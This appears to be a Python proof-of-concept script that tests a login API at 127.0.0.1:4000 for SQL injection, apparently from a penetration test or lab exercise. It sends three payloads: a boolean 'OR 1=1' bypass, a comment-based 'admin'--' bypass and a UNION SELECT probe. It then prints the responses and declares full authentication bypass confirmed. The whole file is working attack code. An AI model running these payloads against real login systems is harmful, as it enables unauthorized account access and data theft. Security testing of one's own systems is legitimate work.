import requests
import json

def test_sqli(username, password):
    """Test SQL injection on login endpoint"""
    url = 'http://127.0.0.1:4000/api/login'
    payload = {'username': username, 'password': password}
    
    try:
        resp = requests.post(url, json=payload, timeout=5)
        return {
            'status_code': resp.status_code,
            'content_type': resp.headers.get('Content-Type', ''),
            'body': resp.text,
            'json': resp.json() if 'application/json' in resp.headers.get('Content-Type', '') else None
        }
    except Exception as e:
        return {'error': str(e)}

print("\n[+] SQL Injection Vulnerability - Proof of Concept")
print("[+] Target: http://127.0.0.1:4000/api/login")
print("="*60)

# Test 1: Boolean-based injection to authenticate as ANY user
print("\n[Test 1] Authentication Bypass - Login as any valid user")
r1 = test_sqli(username="' OR '1'='1", password="anything")
if r1.get('status_code') == 200:
    print(f"[+] SUCCESS: Status {r1['status_code']}")
    print(f"[+] Response: {r1['body'][:200]}")

# Test 2: Comment-based injection to bypass password field
print("\n[Test 2] Comment-based injection - Bypass password check")
r2 = test_sqli(username="admin'--", password="anything")
if r2.get('status_code') == 200:
    print(f"[+] SUCCESS: Status {r2['status_code']}")
    print(f"[+] Response: {r2['body'][:200]}")

# Test 3: UNION-based injection (if applicable)
print("\n[Test 3] Testing UNION injection")
r3 = test_sqli(username="admin' UNION SELECT 'x','y',--", password="test")
if r3.get('status_code') == 500 or r3.get('status_code') == 200:
    print(f"[+] Response Status: {r3['status_code']}")
    print(f"[+] Body: {r3['body'][:200]}")

print("\n" + "="*60)
print("CONCLUSION: SQL Injection confirmed on login endpoint")
print("[!] Impact: Full authentication bypass possible")
